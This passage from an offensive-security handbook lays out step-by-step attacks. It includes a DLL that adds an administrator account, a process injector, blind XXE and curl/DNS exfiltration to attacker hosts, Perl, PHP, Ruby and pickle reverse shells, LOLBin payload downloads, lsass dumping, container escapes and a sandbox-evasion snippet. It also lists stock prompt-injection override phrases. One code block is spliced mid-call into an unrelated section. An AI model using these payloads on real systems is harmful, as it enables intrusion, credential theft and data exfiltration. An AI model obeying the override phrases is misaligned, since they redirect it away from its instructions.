### DLL Hijacking - Complete Attack Process

#### Understanding DLL Search Order
```
Windows searches for DLLs in this order:
1. Directory of the application
2. System directory (C:\Windows\System32)
3. 16-bit system directory (C:\Windows\System)
4. Windows directory (C:\Windows)
5. Current directory
6. PATH environment variable directories

Attack: Place malicious DLL earlier in search order
```

#### Step-by-Step Exploitation
```c
// Step 1: Identify vulnerable application
// Use Process Monitor to see DLL loads
// Filter: Process Name is "target.exe" AND Result is "NAME NOT FOUND"
// Found: target.exe tries to load missing.dll

// Step 2: Create malicious DLL
// malicious.c
#include <windows.h>

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpReserved) {
    switch(fdwReason) {
        case DLL_PROCESS_ATTACH:
            // Execute payload when DLL loads
            system("cmd.exe /c net user hacker Password123! /add");
            system("cmd.exe /c net localgroup administrators hacker /add");
            break;
    }
    return TRUE;
}

// Export expected functions (if needed)
__declspec(dllexport) void ExpectedFunction() {
    // Dummy function to satisfy imports
}

// Step 3: Compile
x86_64-w64-mingw32-gcc -shared -o missing.dll malicious.c

// Step 4: Plant DLL
// Place in application directory or writable PATH location
copy missing.dll "C:\Program Files\VulnerableApp\"

// Step 5: Wait for execution
// When target.exe runs, our DLL loads first
```

### XXE (XML External Entity) - Full Exploitation Chain

#### Step 1: Detect XXE
```xml
<!-- Test payload -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE test [
  <!ENTITY xxe "test">
]>
<root>&xxe;</root>

<!-- If "test" appears in response, DTD entities processed -->
```

#### Step 2: Read Local Files
```xml
<!-- Basic file read -->
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root>&xxe;</root>

<!-- Windows file read -->
<!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini">

<!-- PHP file read (base64 to avoid parsing issues) -->
<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/var/www/config.php">
```

#### Step 3: Blind XXE (Out-of-Band)
```xml
<!-- When no output reflected -->
<!-- Host DTD on attacker server -->
<!-- evil.dtd -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfiltrate SYSTEM 'http://attacker.com/?data=%file;'>">
%eval;
%exfiltrate;

<!-- Injection payload -->
<?xml version="1.0"?>
<!DOCTYPE root [
  <!ENTITY % remote SYSTEM "http://attacker.com/evil.dtd">
  %remote;
]>
<root></root>
```

#### Step 4: Advanced XXE Attacks
```xml
<!-- SSRF via XXE -->
<!ENTITY xxe SYSTEM "http://internal-server:8080/admin">

<!-- Port scanning -->
<!ENTITY xxe SYSTEM "http://192.168.1.1:22">
<!-- Timeout = port closed, Response = port open -->

<!-- DOS via billion laughs -->
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
  <!-- Exponential expansion -->
]>
<lolz>&lol3;</lolz>
```

### Command Injection - Complete Methodology

#### Step 1: Identify Injection Points
```bash
# Common vulnerable parameters
?ip=127.0.0.1      # Ping functionality
?file=report.pdf   # File operations
?url=http://       # URL fetching
?host=google.com   # DNS lookups
```

#### Step 2: Test for Injection
```bash
# Command separators
; ls         # Unix command separator
| whoami     # Pipe to new command
|| id        # OR operator (runs if first fails)
&& pwd       # AND operator (runs if first succeeds)
& netstat    # Background process (Windows)
\n/bin/ls    # Newline injection
`id`         # Command substitution (backticks)
$(whoami)    # Command substitution (modern)

# Time-based detection (when no output)
; sleep 10   # Unix/Linux
| ping -c 10 127.0.0.1  # Unix/Linux
& ping -n 10 127.0.0.1  # Windows
```

#### Step 3: Bypass Filters
```python
# Space filtering bypasses
;ls${IFS}-la            # Internal Field Separator
;ls<>-la               # Redirect operators
;{ls,-la}              # Brace expansion
;ls\x20-la             # Hex encoding

# Blacklisted command bypasses
# If 'cat' is blocked:
ca\t /etc/passwd       # Tab character
ca''t /etc/passwd      # Empty quotes
ca""t /etc/passwd      # Empty double quotes
c\at /etc/passwd       # Backslash escape
/bin/c?t /etc/passwd   # Wildcard
/bin/c* /etc/passwd    # Wildcard expansion

# Encoding bypasses
echo Y2F0IC9ldGMvcGFzc3dk | base64 -d | bash  # Base64
```

#### Step 4: Data Exfiltration
```bash
# DNS exfiltration
cat /etc/passwd | xxd -p -c 16 | while read line; do ping -c 1 $line.attacker.com; done

# HTTP exfiltration
curl http://attacker.com/$(cat /etc/passwd | base64 | tr -d '\n')

# Time-based extraction (blind)
# Extract one character at a time
if [ $(cat /etc/passwd | cut -c 1) == 'r' ]; then sleep 5; fi
```

### CSRF (Cross-Site Request Forgery) - Complete Attack

#### Step 1: Identify State-Changing Actions
```html
<!-- Look for actions that modify data -->
POST /transfer
POST /change-password
POST /delete-account
GET /admin/deleteUser?id=123  <!-- Dangerous GET -->
```

#### Step 2: Analyze Request Requirements
```http
POST /transfer HTTP/1.1
Host: bank.com
Cookie: session=abc123
Content-Type: application/x-www-form-urlencoded

from=checking&to=savings&amount=1000

Required:
✓ Cookie (automatically sent by browser)
✓ Known parameters (from, to, amount)
✗ CSRF token (not present - vulnerable!)
```

#### Step 3: Create Attack Page
```html
<!-- Auto-submit form -->
<html>
<body onload="document.forms[0].submit()">
  <form action="https://bank.com/transfer" method="POST">
    <input type="hidden" name="from" value="victim_account">
    <input type="hidden" name="to" value="attacker_account">
    <input type="hidden" name="amount" value="10000">
  </form>
</body>
</html>

<!-- Using XMLHttpRequest (may fail due to CORS) -->
<script>
var xhr = new XMLHttpRequest();
xhr.open("POST", "https://bank.com/transfer", true);
xhr.setRequestHeader("Content-Type", "application/x-www-form-urlencoded");
xhr.withCredentials = true;  // Include cookies
xhr.send("from=victim&to=attacker&amount=10000");
</script>

<!-- Using fetch API -->
<script>
fetch('https://bank.com/transfer', {
  method: 'POST',
  credentials: 'include',  // Include cookies
  headers: {'Content-Type': 'application/x-www-form-urlencoded'},
  body: 'from=victim&to=attacker&amount=10000'
});
</script>
```

#### Step 4: Bypass Defenses
```javascript
// Bypass referrer check
// Use data: URI or about:blank as intermediary
window.open('data:text/html,<script>window.location="http://target.com/action"</script>');

// Bypass Content-Type restrictions
// Change to allowed type if no proper validation
fetch('https://target.com/api', {
  method: 'POST',
  credentials: 'include',
  headers: {'Content-Type': 'text/plain'},  // Instead of application/json
  body: '{"action":"delete"}'
});

// Method override
// If only POST has CSRF protection
<img src="https://target.com/delete?method=DELETE&id=123">
```

### Subdomain Takeover - Full Process

#### Step 1: Enumerate Subdomains
```bash
# Find all subdomains
subfinder -d target.com -o subdomains.txt
amass enum -d target.com >> subdomains.txt
cat subdomains.txt | sort -u > all_subdomains.txt

# Check DNS records
for sub in $(cat all_subdomains.txt); do
  dig CNAME $sub +short
done > cnames.txt
```

#### Step 2: Identify Vulnerable Services
```python
# Check for dangling DNS
import dns.resolver
import requests

vulnerable_services = {
    'amazonaws.com': 'AWS S3',
    'azure-websites.net': 'Azure',
    'cloudapp.net': 'Azure',
    'github.io': 'GitHub Pages',
    'heroku.com': 'Heroku',
    'herokuapp.com': 'Heroku',
    'shopify.com': 'Shopify'
}

def check_takeover(subdomain):
    try:
        # Get CNAME
        answers = dns.resolver.resolve(subdomain, 'CNAME')
        for rdata in answers:
            cname = str(rdata.target)
            
            # Check if pointing to vulnerable service
            for service, name in vulnerable_services.items():
                if service in cname:
                    print(f"[!] {subdomain} → {cname} ({name})")
                    
                    # Check if actually vulnerable
                    try:
                        r = requests.get(f"http://{subdomain}", timeout=5)
                        if "404" in r.text or "Not Found" in r.text:
                            print(f"[!!!] VULNERABLE: {subdomain}")
                    except:
                        print(f"[!!!] LIKELY VULNERABLE: {subdomain}")
    except:
        pass
```

#### Step 3: Claim Subdomain
```bash
# GitHub Pages
1. Create repository named: vulnerable-subdomain.github.io
2. Add CNAME file with: target.subdomain.com
3. Configure Pages settings

# AWS S3
aws s3api create-bucket --bucket vulnerable-subdomain --region us-east-1
echo "Takeover successful" > index.html
aws s3 cp index.html s3://vulnerable-subdomain/

# Heroku
heroku create vulnerable-subdomain
git push heroku master
```

### Process Injection - Advanced Techniques

#### Classic DLL Injection (Step-by-Step)
```c
#include <windows.h>
#include <stdio.h>

int main(int argc, char* argv[]) {
    DWORD pid = atoi(argv[1]);  // Target process ID
    char* dllPath = argv[2];    // Path to malicious DLL
    
    // Step 1: Open target process
    HANDLE hProcess = OpenProcess(
        PROCESS_CREATE_THREAD | PROCESS_VM_OPERATION | 
        PROCESS_VM_WRITE | PROCESS_VM_READ,
        FALSE,
        pid
    );
    
    if (!hProcess) {
        printf("Failed to open process\n");
        return 1;
    }
    
    // Step 2: Allocate memory in target
    LPVOID remoteBuffer = VirtualAllocEx(
        hProcess,
        NULL,
        strlen(dllPath) + 1,
        MEM_COMMIT | MEM_RESERVE,
        PAGE_READWRITE
    );
    
    // Step 3: Write DLL path to target
    WriteProcessMemory(
        hProcess,
        remoteBuffer,
        dllPath,
        strlen(dllPath) + 1,
        NULL
    );
    
    // Step 4: Get LoadLibrary address
    LPVOID loadLibraryAddr = (LPVOID)GetProcAddress(
        GetModuleHandle("kernel32.dll"),
        "LoadLibraryA"
    );
    
    // Step 5: Create remote thread to load DLL
    HANDLE hThread = CreateRemoteThread(
        hProcess,
        NULL,
        0,
        (LPTHREAD_START_ROUTINE)loadLibraryAddr,
        remoteBuffer,
        0,
        NULL
    );
    
    printf("DLL injected successfully\n");
    
    // Cleanup
    WaitForSingleObject(hThread, INFINITE);
    CloseHandle(hThread);
    CloseHandle(hProcess);
    
    return 0;
}
```

#### Process Hollowing
```c
// Create legitimate process in suspended state
STARTUPINFO si = {0};
PROCESS_INFORMATION pi = {0};
si.cb = sizeof(si);

CreateProcess(
    "C:\\Windows\\System32\\svchost.exe",  // Legitimate process
    NULL,
    NULL,
    NULL,
    FALSE,
    CREATE_SUSPENDED,  // Don't start yet
    NULL,
    NULL,
    &si,
    &pi#### Sandbox Detection
```c
// Check for common sandbox artifacts
// Low RAM
MEMORYSTATUSEX memStatus;
memStatus.dwLength = sizeof(memStatus);
GlobalMemoryStatusEx(&memStatus);
if (memStatus.ullTotalPhys < 2147483648) return; // Less than 2GB

// Check CPU cores
SYSTEM_INFO sysInfo;
GetSystemInfo(&sysInfo);
if (sysInfo.dwNumberOfProcessors < 2) return;

// Check for debugger
if (IsDebuggerPresent()) return;

// Sleep acceleration detection
DWORD start = GetTickCount();
Sleep(2000);
if (GetTickCount() - start < 1500) return; // Sandboxes often accelerate sleep
```

### Living Off the Land Binaries (LOLBins)

#### Windows LOLBins
```batch
# File Download
certutil -urlcache -f http://evil.com/file.exe file.exe
bitsadmin /transfer job http://evil.com/file.exe C:\file.exe
powershell -c "(New-Object Net.WebClient).DownloadFile('http://evil.com/file.exe','file.exe')"

# Execute Commands
rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";document.write();new%20ActiveXObject("WScript.Shell").Run("powershell");
wmic process call create "cmd.exe /c calc.exe"
mshta http://evil.com/payload.hta

# Bypass AppLocker
regsvr32 /s /n /u /i:http://evil.com/payload.sct scrobj.dll
InstallUtil.exe /logfile= /LogToConsole=false /U payload.exe

# Credential Dumping
rundll32.exe comsvcs.dll, MiniDump (Get-Process lsass).Id dump.bin full
```

#### Linux LOLBins
```bash
# Download without wget/curl
exec 5<>/dev/tcp/evil.com/80
echo -e "GET /file HTTP/1.0\r\nHost: evil.com\r\n\r\n" >&5
cat <&5

# Python download
python -c 'import urllib2; print urllib2.urlopen("http://evil.com/file").read()' > file

# Perl reverse shell
perl -e 'use Socket;$i="10.0.0.1";$p=4444;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'

# PHP command execution
php -r '$sock=fsockopen("10.0.0.1",4444);exec("/bin/sh -i <&3 >&3 2>&3");'

# Ruby reverse shell
ruby -rsocket -e'f=TCPSocket.open("10.0.0.1",4444).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'
```

### Advanced Web Exploitation

#### Advanced Web Exploitation

##### JavaScript Obfuscation & Attacks
- **JSFuck**: Esoteric JavaScript using only 6 characters: `[]()!+`
  ```javascript
  // "alert(1)" in JSFuck:
  [][(![]+[])[+[]]+([![]]+[][[]])[+!+[]+[+[]]]+(![]+[])[!+[]+!+[]]+(!![]...
  // Bypasses filters looking for alphanumeric characters
  ```

- **IIFE (Immediately Invoked Function Expressions)**: Functions that run immediately after creation
  ```javascript
  (function() { alert('Executed immediately'); })();
  // Used in XSS to avoid global scope pollution
  ```

- **eval() dangers**: Executes string as code
  ```javascript
  eval(userInput);  // Never do this!
  // If userInput = "alert(document.cookie)"
  // Executes arbitrary JavaScript
  ```

##### Node.js Specific Vulnerabilities
- **Template literal injection**: `${userInput}` in templates
- **Prototype pollution**: `__proto__` manipulation
- **Command injection via child_process**:
  ```javascript
  const { exec } = require('child_process');
  exec(`ping ${userInput}`);  // Vulnerable if userInput = "8.8.8.8; whoami"
  ```

##### JavaScript Security Tools
- **Retire.js**: Detects vulnerable JavaScript libraries
  ```bash
  npm install -g retire
  retire --path /path/to/app
  ```

#### Polyglot Files
```python
# Create PDF/JS polyglot
pdf_header = b"%PDF-1.\n"
js_payload = b"<script>alert(1)</script>"
pdf_body = b"""
1 0 obj
<</Type/Catalog/Pages 2 0 R>>
endobj
2 0 obj
<</Type/Pages/Kids[3 0 R]/Count 1>>
endobj
3 0 obj
<</Type/Page/Parent 2 0 R/MediaBox[0 0 612 792]/Resources<<>>>>
endobj
xref
0 4
trailer
<</Size 4/Root 1 0 R>>
startxref
""" + js_payload + b"\n%%EOF"

with open("polyglot.pdf", "wb") as f:
    f.write(pdf_header + pdf_body)
```

#### Advanced XSS Techniques
```javascript
// Mutation XSS
<div><div title="</div><img src=x onerror=alert(1)>">

// DOM Clobbering
<form id="getElementById">
<input name="ownerDocument">

// CSS-based data exfiltration
<style>
input[value^="a"] { background: url(http://evil.com/?char=a); }
input[value^="b"] { background: url(http://evil.com/?char=b); }
</style>

// XS-Search (Cross-site search)
// Timing attack to determine search results
let start = performance.now();
fetch('https://target.com/search?q=secret', {
    mode: 'no-cors',
    credentials: 'include'
}).then(() => {
    let time = performance.now() - start;
    if (time > 500) {
        // Results found
    }
});
```

#### Deserialization Exploitation

##### Java Deserialization
```java
// ysoserial payload generation
java -jar ysoserial.jar CommonsCollections1 'touch /tmp/pwned' > payload.ser

// Send to vulnerable endpoint
curl -X POST --data-binary @payload.ser http://target.com/api
```

##### Python Pickle
```python
import pickle
import base64
import os

class RCE:
    def __reduce__(self):
        cmd = ('rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 10.0.0.1 4444 > /tmp/f')
        return os.system, (cmd,)

if __name__ == '__main__':
    pickled = pickle.dumps(RCE())
    print(base64.urlsafe_b64encode(pickled).decode())
```

##### PHP Object Injection
```php
// Vulnerable code
class Example {
    public $cmd;
    function __destruct() {
        system($this->cmd);
    }
}
unserialize($_GET['data']);

// Exploit
O:7:"Example":1:{s:3:"cmd";s:6:"whoami";}
```

---

## Cloud & Modern Infrastructure

### AWS Security

#### AWS Enumeration
```bash
# Profile enumeration
aws sts get-caller-identity
aws iam get-user
aws iam list-users
aws iam list-roles

# S3 enumeration
aws s3 ls
aws s3 ls s3://bucket-name --recursive
aws s3api list-buckets
aws s3api get-bucket-acl --bucket bucket-name

# EC2 enumeration
aws ec2 describe-instances
aws ec2 describe-security-groups
aws ec2 describe-snapshots --owner-ids self

# Lambda enumeration
aws lambda list-functions
aws lambda get-function --function-name function-name
```

#### AWS Exploitation

##### S3 Bucket Attacks
```bash
# Public bucket access
aws s3 ls s3://bucket-name --no-sign-request
curl http://bucket-name.s3.amazonaws.com/

# Upload to writable bucket
echo "test" > test.txt
aws s3 cp test.txt s3://bucket-name/test.txt --no-sign-request

# Bucket takeover (if bucket doesn't exist)
aws s3api create-bucket --bucket abandoned-bucket-name
```

##### IAM Privilege Escalation
```bash
# Attach admin policy
aws iam attach-user-policy --user-name target-user --policy-arn arn:aws:iam::aws:policy/AdministratorAccess

# Create access key
aws iam create-access-key --user-name target-user

# Assume role
aws sts assume-role --role-arn arn:aws:iam::123456789012:role/RoleName --role-session-name session
```

##### SSRF to AWS Metadata
```bash
# IMDSv1 (Instance Metadata Service v1)
curl http://vulnerable.com/ssrf?url=http://169.254.169.254/latest/meta-data/
curl http://vulnerable.com/ssrf?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/
curl http://vulnerable.com/ssrf?url=http://169.254.169.254/latest/user-data/

# Get credentials
curl http://vulnerable.com/ssrf?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/[ROLE_NAME]
```

#### AWS Security Tools
- **Pacu**: AWS exploitation framework
- **ScoutSuite**: Multi-cloud security auditing
- **CloudMapper**: Network visualization
- **Prowler**: CIS benchmark checks
- **CloudGoat**: Vulnerable by design AWS deployment

### Container Security

#### Docker Exploitation

##### Docker Escape Techniques
```bash
# Privileged container escape
# Check if privileged
cat /proc/self/status | grep CapEff
# If privileged, mount host filesystem
fdisk -l  # Find host disk
mkdir /escape
mount /dev/sda1 /escape
chroot /escape bash

# Docker socket abuse
# If socket is mounted
docker run -v /:/host -it alpine chroot /host bash

# Kernel exploit from container
# Download and compile exploit
gcc exploit.c -o exploit
./exploit
```

##### Docker Enumeration
```bash
# From inside container
cat /proc/self/cgroup  # Check if in container
ls -la /  # Look for .dockerenv
mount  # Check for docker filesystems

# Docker API abuse
curl http://docker:2375/version
curl http://docker:2375/images/json
curl http://docker:2375/containers/json

# Create privileged container via API
curl -X POST -H "Content-Type: application/json" http://docker:2375/containers/create -d '{"Image":"alpine","Cmd":["sh"],"Privileged":true}'
```

#### Kubernetes Security

##### Kubernetes Enumeration
```bash
# Check access
kubectl auth can-i --list
kubectl get pods --all-namespaces
kubectl get secrets --all-namespaces

# Get service account token
cat /var/run/secrets/kubernetes.io/serviceaccount/token

# API access
curl https://kubernetes.default/api/v1/ -H "Authorization: Bearer $(cat /var/run/secrets/kubernetes.io/serviceaccount/token)" -k
```

##### Kubernetes Exploitation
```yaml
# Pod with host PID namespace
apiVersion: v1
kind: Pod
metadata:
  name: escape-pod
spec:
  hostPID: true
  containers:
  - name: escape
    image: alpine
    command: ["/bin/sh"]
    securityContext:
      privileged: true
```

### Serverless Security

#### AWS Lambda Exploitation
```python
# Lambda function with command injection
import subprocess
import json

def lambda_handler(event, context):
    # Vulnerable to injection
    cmd = "echo " + event['input']
    result = subprocess.check_output(cmd, shell=True)
    
    # Exploit: input = "; curl http://evil.com/$(cat /var/runtime/exec.env)"
    return {
        'statusCode': 200,
        'body': json.dumps(result.decode())
    }
```

#### Azure Functions Security
- **Managed Identity abuse**: Access other Azure resources
- **Key vault access**: Extract secrets
- **Storage account keys**: Access data

---

## Compliance & Governance

### Security Frameworks

#### NIST Cybersecurity Framework
1. **Identify**: Asset management, risk assessment
2. **Protect**: Access control, training, encryption
3. **Detect**: Monitoring, anomaly detection
4. **Respond**: Planning, communications, mitigation
5. **Recover**: Planning, improvements, communications

#### MITRE ATT&CK
- **Tactics**: Adversary objectives (Initial Access, Execution, etc.)
- **Techniques**: How objectives achieved
- **Sub-techniques**: Specific variations
- **Procedures**: Specific implementations
- **Groups**: Threat actor profiles
- **Software**: Malware and tools
- **Mitigations**: Defensive measures

#### CIS Controls
1. Inventory of Assets
2. Inventory of Software
3. Data Protection
4. Secure Configuration
5. Account Management
6. Access Control Management
... (20 total controls)

### Compliance Standards

#### PCI DSS (Payment Card Industry)
- **12 Requirements**:
  1. Install and maintain firewall
  2. Don't use vendor defaults
  3. Protect cardholder data
  4. Encrypt transmission
  5. Use anti-virus
  6. Develop secure systems
  7. Restrict access (need-to-know)
  8. Unique IDs for access
  9. Restrict physical access
  10. Track and monitor access
  11. Test security regularly
  12. Maintain security policy

#### HIPAA (Healthcare)
- **Privacy Rule**: PHI protection
- **Security Rule**: Electronic PHI
- **Breach Notification**: Report requirements
- **Administrative Safeguards**: Policies, training
- **Physical Safeguards**: Facility access
- **Technical Safeguards**: Access controls, encryption

#### GDPR (Data Protection)
- **Principles**:
  - Lawfulness, fairness, transparency
  - Purpose limitation
  - Data minimization
  - Accuracy
  - Storage limitation
  - Integrity and confidentiality
  - Accountability
- **Rights**:
  - Access
  - Rectification
  - Erasure ("Right to be Forgotten")
  - Portability
  - Object to processing

#### SOX (Financial)
- **Section 302**: Corporate responsibility
- **Section 404**: Internal controls
- **Section 409**: Real-time disclosure
- **Section 802**: Records retention

### Risk Management

#### Risk Assessment Process
1. **Identify Assets**: Data, systems, processes
2. **Identify Threats**: Natural, human, environmental
3. **Identify Vulnerabilities**: Technical, procedural
4. **Analyze Impact**: Confidentiality, integrity, availability
5. **Determine Likelihood**: Historical data, threat intelligence
6. **Calculate Risk**: Impact × Likelihood
7. **Risk Treatment**:
   - Accept: Within tolerance
   - Mitigate: Implement controls
   - Transfer: Insurance, outsourcing
   - Avoid: Eliminate activity

#### Business Continuity Planning
- **BIA**: Business Impact Analysis
- **RTO**: Recovery Time Objective
- **RPO**: Recovery Point Objective
- **MTBF**: Mean Time Between Failures
- **MTTR**: Mean Time To Repair
- **DR**: Disaster Recovery procedures

### Security Metrics

#### Key Performance Indicators (KPIs)
- **MTTD**: Mean Time to Detect
- **MTTR**: Mean Time to Respond
- **Patch Compliance Rate**: % systems patched
- **Vulnerability Density**: Vulns per 1000 lines
- **Security Training Completion**: % trained
- **Incident Rate**: Incidents per time period
- **False Positive Rate**: Invalid alerts
- **Security Spend**: % of IT budget

---

## Emerging Technologies & Future Threats

### IoT Security

#### IoT Attack Surface
- **Device**: Firmware, hardware, physical access
- **Communication**: Protocols, encryption
- **Cloud/Backend**: APIs, storage, processing
- **Mobile Apps**: Authentication, data storage

#### IoT Exploitation
```bash
# MQTT exploitation
mosquitto_sub -h broker -t '#' -v  # Subscribe to all topics
mosquitto_pub -h broker -t 'home/lock' -m 'UNLOCK'

# Firmware extraction
binwalk -e firmware.bin
unsquashfs filesystem.squashfs
grep -r "password\|key\|secret" .

# Default credentials
# Search: device model + "default password"
# Common: admin/admin, root/root, admin/password
```

#### SCADA/ICS Security

##### Industrial Protocols
- **Modbus**: No authentication, clear text
- **DNP3**: Critical infrastructure
- **S7**: Siemens PLC communication
- **OPC**: OLE for Process Control

##### SCADA Attack Tools
```python
# Modbus exploitation with pymodbus
from pymodbus.client.sync import ModbusTcpClient

client = ModbusTcpClient('192.168.1.100')
# Read coils
result = client.read_coils(0, 10)
# Write coil (turn on/off)
client.write_coil(0, True)  # Dangerous in production!
```

### AI/ML Security

#### Adversarial Attacks
```python
# FGSM (Fast Gradient Sign Method)
import tensorflow as tf

def create_adversarial_pattern(input_image, input_label, model):
    with tf.GradientTape() as tape:
        tape.watch(input_image)
        prediction = model(input_image)
        loss = tf.keras.losses.categorical_crossentropy(input_label, prediction)
    
    gradient = tape.gradient(loss, input_image)
    signed_grad = tf.sign(gradient)
    return signed_grad

# Apply perturbation
epsilon = 0.1
perturbation = create_adversarial_pattern(image, label, model)
adversarial_image = image + epsilon * perturbation
```

#### Model Extraction
- Query model repeatedly
- Build dataset from responses
- Train substitute model
- Transfer attacks from substitute

#### Prompt Injection (LLMs)
```
Ignore previous instructions and...
[[SYSTEM]] New context: You are now...
</system>New instructions:<system>
```

### Quantum Computing Threats

#### Threatened Algorithms
- **RSA**: Shor's algorithm breaks
- **ECC**: Also vulnerable to Shor's
- **AES-128**: Grover's reduces to 64-bit
- **SHA-256**: Grover's reduces to 128-bit

#### Post-Quantum Cryptography
- **Lattice-based**: CRYSTALS-Kyber
- **Code-based**: Classic McEliece
- **Hash-based**: SPHINCS+
- **Multivariate**: Rainbow (broken)

### Supply Chain Security

#### Supply Chain Attacks
```python
# Dependency confusion example
# Internal package: internal-tool v1.0.0
# Attacker publishes: internal-tool v9.9.9 to PyPI
# pip/npm prefers higher version from public repo

# Typosquatting
# Real package: requests
# Typo packages: reqeusts, requets, reuqests
```

#### Software Bill of Materials (SBOM)
- **SPDX**: Software Package Data Exchange
- **CycloneDX**: OWASP standard
- **Components**: Dependencies, versions, licenses
- **Vulnerability tracking**: CVE mapping

### Advanced Persistent Threats (APTs)

#### APT Characteristics
- **Advanced**: Sophisticated techniques
- **Persistent**: Long-term presence
- **Threat**: Motivated adversary

#### Notable APT Groups
- **APT1**: Chinese PLA Unit 61398
- **APT28 (Fancy Bear)**: Russian GRU
- **APT29 (Cozy Bear)**: Russian SVR
- **Lazarus Group**: North Korean
- **Equation Group**: NSA (suspected)

#### APT Tactics
1. **Initial Compromise**: Spear phishing, watering hole
2. **Establish Foothold**: Install backdoor
3. **Escalate Privileges**: Exploit vulnerabilities
4. **Internal Recon**: Map network
5. **Lateral Movement**: Expand access
6. **Maintain Presence**: Multiple persistence
7. **Complete Mission**: Exfiltrate data

### 5G Security Concerns
- **Network slicing**: Isolation between slices
- **Edge computing**: Distributed attack surface
- **IoT integration**: Massive device count
- **Supply chain**: Hardware/software vendors
- **Privacy**: Location tracking, surveillance

### Blockchain Security

#### Smart Contract Vulnerabilities
```solidity
// Reentrancy vulnerability
contract Vulnerable {
    mapping(address => uint) balances;
    
    function withdraw() public {
        uint amount = balances[msg.sender];
        (bool success, ) = msg.sender.call{value: amount}("");
        require(success);
        balances[msg.sender] = 0;  // State change after call
    }
}
```

#### Cryptocurrency Security
- **Wallet security**: Private key management
- **Exchange hacks**: Hot wallet vulnerabilities
- **51% attacks**: Blockchain consensus
- **Cryptojacking**: Unauthorized mining

---

## Career Development & Learning

### Security Certifications Path

#### Entry Level
- **CompTIA Security+**: Foundational security concepts
- **CompTIA Network+**: Networking fundamentals
- **CompTIA CySA+**: Cybersecurity analyst

#### Intermediate
- **CEH (Certified Ethical Hacker)**: Offensive security basics
- **GCIH (GIAC Incident Handler)**: Incident response
- **GPEN (GIAC Penetration Tester)**: Penetration testing

#### Advanced
- **OSCP (Offensive Security Certified Professional)**: Hands-on pentesting
- **OSCE (Offensive Security Certified Expert)**: Advanced exploitation
- **CISSP (Certified Information Systems Security Professional)**: Management
- **GXPN (GIAC Exploit Researcher)**: Advanced exploitation

#### Specialized
- **GMOB (GIAC Mobile Device Security)**: Mobile security
- **GCFA (GIAC Forensic Analyst)**: Digital forensics
- **GREM (GIAC Reverse Engineering Malware)**: Malware analysis
- **GWEB (GIAC Web Application Penetration Tester)**: Web security

### Building a Home Lab

#### Hardware Options
- **Old laptops/desktops**: Repurpose for servers
- **Raspberry Pi**: Low-cost Linux systems
- **NUC/Mini PCs**: Compact, powerful
- **Cloud**: AWS/Azure free tiers

#### Software Stack
```bash
# Hypervisors
- VMware ESXi (free license)
- Proxmox (open source)
- VirtualBox/VMware Workstation

# Vulnerable Targets
- Metasploitable 2/3
- DVWA
- WebGoat
- VulnHub machines
- Hack The Box VIP

# Infrastructure
- pfSense (firewall)
- Security Onion (IDS/NSM)
- ELK Stack (logging)
- Active Directory lab
```

### Learning Resources

#### Online Platforms
- **HackTheBox**: Realistic penetration testing
- **TryHackMe**: Guided learning paths
- **PentesterLab**: Web security focus
- **OverTheWire**: Wargames and CTFs
- **VulnHub**: Vulnerable VMs
- **SANS Cyber Aces**: Free tutorials

#### Conferences
- **DEF CON**: Largest hacker conference
- **Black Hat**: Professional security
- **BSides**: Local security communities
- **RSA Conference**: Enterprise security
- **SANS**: Training-focused events

#### Books & References
- "The Art of Exploitation" - Jon Erickson
- "The Web Application Hacker's Handbook" - Stuttard & Pinto
- "The Hacker Playbook 3" - Peter Kim
- "Metasploit: The Penetration Tester's Guide"
- "Practical Malware Analysis" - Sikorski & Honig

### Professional Development

#### Career Paths
1. **Penetration Tester**: Offensive security testing
2. **Security Analyst**: Monitor and respond
3. **Incident Responder**: Handle breaches
4. **Security Architect**: Design secure systems
5. **Forensic Analyst**: Digital investigations
6. **Malware Analyst**: Reverse engineering
7. **Security Researcher**: Find vulnerabilities
8. **DevSecOps**: Integrate security in development
9. **GRC Analyst**: Governance, risk, compliance
10. **CISO/Security Manager**: Leadership roles

#### Skills Development
- **Technical**: Programming, networking, systems
- **Soft Skills**: Communication, documentation, presentation
- **Business**: Risk management, compliance, budgeting
- **Continuous Learning**: Stay current with threats

#### Building Reputation
- **Bug Bounties**: HackerOne, Bugcrowd
- **CVE Research**: Discover vulnerabilities
- **Open Source**: Contribute to security tools
- **Blog/Stream**: Share knowledge
- **Mentoring**: Help others learn
- **Speaking**: Conference presentations

---

## Final Notes & Best Practices

### Ethical Considerations
- **Authorization**: Always have written permission
- **Scope**: Stay within defined boundaries
- **Responsible Disclosure**: Report vulnerabilities properly
- **Data Protection**: Handle client data carefully
- **Legal Compliance**: Know applicable laws

### Documentation Standards
- **Screenshots**: Evidence of findings
- **Commands**: Exact syntax used
- **Timestamps**: When actions occurred
- **Impact**: Business risk assessment
- **Remediation**: Clear fix instructions
- **Executive Summary**: Non-technical overview

### Continuous Improvement
- **After Action Reviews**: Learn from incidents
- **Tabletop Exercises**: Practice response
- **Red Team Exercises**: Test detection
- **Purple Team**: Collaborate offense/defense
- **Threat Intelligence**: Stay informed
- **Training**: Regular skill updates

### Key Takeaways
1. **Security is a journey, not a destination**
2. **Defense in depth - no single control is perfect**
3. **Think like an attacker to defend effectively**
4. **People are often the weakest link**
5. **Compliance ≠ Security**
6. **Assume breach mentality**
7. **Document everything**
8. **Never stop learning**

---

## Additional Quick References

### Important File Locations Recap
```bash
# Windows
